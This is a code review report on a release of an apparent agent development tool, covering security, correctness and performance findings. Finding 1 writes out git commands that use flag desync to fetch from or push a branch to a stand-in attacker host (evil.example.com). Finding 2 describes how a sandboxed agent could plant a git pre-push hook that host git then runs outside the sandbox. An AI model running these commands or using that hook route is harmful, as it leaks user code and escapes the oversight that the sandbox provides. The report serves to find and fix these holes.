# v0.4.0 code review round 1

Base `c2039bf02` (main at v0.3.40 close). Tip `1cd114461`. 80 commits, 442 files, +8092/-14998.
Reviewer: Opus. Findings only, no fixes.

Checks that passed, no finding:

- P920 baseline: built old 0090-0140 chain (embed order at base) and new `0140_p920_baseline` in
  sqlite 3.53.1. Results: 126 schema objects each, `sqlite_master` and table data identical, 0141-0143
  apply clean on old chain.
- CLI-credentials rule: no added Go line reads a token, key or auth header.
- Removed state actions, settings, prompt ids and event kinds: only `removedStateActions`, migration
  0143 and `task-files.md` prose still name them. No dead callers.
- `git clone` under P921: `cloneSource` takes https, ssh, loopback http or scp form only. A
  positional desync yields a local path at worst, which `GIT_ALLOW_PROTOCOL=https:ssh` blocks.
- P918 `agent.spawn` target defaults to caller's own row (`agentTarget`, `callerRow`) per spec.
- P919 `attach` calls `spaceWritable` under task mutex; `UpdateTask` takes no `taskMu`, so no
  deadlock. A refused adoption lands in Unattached. `markPlaced` stops later re-adoption.
- `reconcileOnMiss` / `flushRepos` run `reconcileRepo` without a task lock: no lock cycle.
- `dropGoneRow` skips host tasks, held worktree ops (`wtops.held` covers `ensureWorktree` create
  window) and rows `editableRow` refuses. No data-loss path found beyond finding 6.

## 1. Architecture, maintainability, security

1. **important (security)**: `apps/kira-space/internal/execcmd/git.go:160` (`parseFlags`) with
   `gitLsRemote` :333, `gitFetchPull` :362, `gitPush` :413. P921 lets any unknown flag pass and
   treats it as boolean. A value flag given its value as a separate arg desyncs positionals:
   Kira checks one argv, git parses another.
   - `git ls-remote --sort refname https://evil.example/x`: Kira sees remote `refname`, pattern URL.
     git contacts URL. Defeats comment :341 "A configured remote name only".
   - `git fetch --depth 1 evil.example.com:x`: fetch from arbitrary SSH host.
   - `git push -o x evil.example.com:repo`: remote `x` passes `CheckGitName`, `evil.example.com:repo`
     matches `reGitPush`. git pushes current branch to attacker host with user's SSH identity.
   Runs on host, outside sandbox, default Allow, no prompt. Same intent as the `--repo` deny the
   deny-list already holds. Old grammar refused unknown flags, so this is new.
   Fix: refuse an unattached unknown long flag (or unknown short flag) followed by a positional,
   requiring `=`/cluster form; or derive value-taking flags from git's own table
   (`git <verb> --git-completion-helper-all`); and check `pos[0]` against configured remotes
   (`git remote`) for ls-remote/fetch/pull/push. Rebuild argv as `flags... --end-of-options pos...`
   once validated.

2. **nit (doc accuracy)**: `docs/v0.4.0/SPEC.md` P917 Result and `internal/agentsandbox/policy.go:197`.
   Result says hooks and config "stay denied". `gitRules` (`profile.go:213`, deny at :223) denies
   them only with `Harden`. P917's `GitRoots` loop grants write to every task repo's common dir,
   repos where the agent has no worktree included. Unhardened scenario: sandboxed agent writes
   `<common>/hooks/pre-push`; Kira's host git (exec push via `runPlanned`, hooks off only when
   `taskHardened`) runs it outside sandbox. Hardened: agent can still rewrite refs of shared repos
   (main, other tasks' branches). `ade-agents.md` documents Harden as opt-in, so design is known.
   Fix: correct Result wording; consider denying `hooks`/`config` writes always (they are
   never legitimately written by an agent run), and pass `-c core.hooksPath=/dev/null` on every
   host-run exec git, not only hardened tasks.

3. **nit**: `apps/kira-space/internal/ade/spawn.go:73`. `LaunchAgent` calls `declareOnUse` before
   name and target refusals. Scenario: `agent.spawn` with taken name and new repo: call refused,
   repo stays declared on task. Fix: run refusal checks first, declare last.

4. **nit**: `apps/kira-space/internal/ade/timelineactions.go:247` (`SetStatus`) with `actorOf`
   (`mailbox.go:36`). Step actor takes `call.SessionID`. A step call with empty session (headless
   run holding a Space grant) stores `status.set` under `actor_session ''`; no surface reads it, call
   succeeds. Fix: refuse step `status.set` with no session, or fall back to the task-level status.

## 2. Functional correctness

5. **pre_existing (important impact)**: `apps/kira-space/internal/ade/taskwatch.go:412` (`take`),
   :432 (`run`). With zero or several live grants on a task (`!one`), `run` only calls
   `notifyBoardNow`; `take` already drained `t.paths`, so the edits never apply as agent writes.
   Scenario: orchestrator plus one spawned child; child edits task `notes.md`. Edit stays as disk
   drift for banner, gets attributed to user on accept. Code identical at base (comment only), so
   not a regression, but it contradicts P923 goal "every agent write lands, keeps who wrote what",
   and P918 makes multi-grant tasks the common case. Fix: attribute per path by session through
   `Tracker.ToolWindow`, as `agentWrote` does, and apply under that caller.

6. **nit**: `apps/kira-space/internal/ade/gonerow.go:68-71` (`goneVerdict`) with `followRow`
   (`reconcile.go`). A row with no own commits has tip ancestor of main, so a missing folder reads
   "merged". Scenario: user `git worktree move`s a fresh row's folder (or deletes it to recreate);
   next reconcile detaches the row as merged. Also memo set before verdict use: a failed
   `DetachBranch` (:30) is not retried until a tip moves. Fix: treat ahead==0 as "gone" only when
   branch ref is gone; follow `git worktree list` for moved paths; set memo after detach succeeds.

7. **nit**: `apps/kira-space/internal/ade/basefollow.go:55-72` (`wantedBase`). Memo key is
   `me.Tip + "\x00" + row.Base`. Candidate rows added or moved later do not recompute. Scenario:
   row B branched from A's tip, A adopted after B's first pass: B stays on main until B's own tip
   moves. Fix: include candidate tips (or inventory generation) in key.

8. **nit**: `apps/kira-space/internal/storage/migrations/0143_p923_drop_review.sql:4`. Pending task files move to
   `invalid` with `problem` left `''`. UI shows invalid file with no reason. Fix: set a problem text
   (e.g. "held edit dropped by update") in same UPDATE.

9. **nit**: `internal/agentmcp/space.go:85-87`. `MaxMessageBytes = 32 KiB` claims to stay "under
   terminal.MaxCommandBytes when quoted". `loginshell.Quote` turns each `'` into 4 bytes, and the
   sandbox note is appended. Scenario: 20 KiB prompt of quotes passes `agent.spawn`, then Compose
   (`tracker.go:782`) refuses the 64 KiB+ command after spawn was accepted. Fix: check quoted length
   at accept time, or cap at `MaxCommandBytes/4` minus note size.

## 3. Performance

10. **important**: `apps/kira-space/internal/storage/repos/adetaskevent.go:210`
    (`LatestSessionStatuses`) called from `apps/kira-space/internal/ade/taskctx.go:182`
    (`Sessions`) with every task session id. Filter is `actor_session IN (...)` plus correlated
    `MAX(rowid)` subquery per row. Only index is `ade_task_events_task (task_id, at)`, so each
    `Sessions()` call scans all of `ade_task_events`, which grows unbounded. Fix: partial index
    `(actor_session, rowid) WHERE kind = 'status.set' AND actor_role = 'step'`, or scope query by
    `task_id`.

11. **nit**: `apps/kira-space/internal/ade/mailbox.go:221-245` (`withWaitingMail`). Loop renders
    `mailText(rows[:n])` for n = 1..len, O(n²) bytes. Bounded by 32 KiB cap, so cheap today. Also,
    oldest message alone over the cap folds nothing. Fix: render per row once, sum lengths.

## 4. Duplication and dead code

None found. Removals leave no orphaned callers (see checks above); no new helper duplicates a
`primitives.md` seam or `families.ts` family.
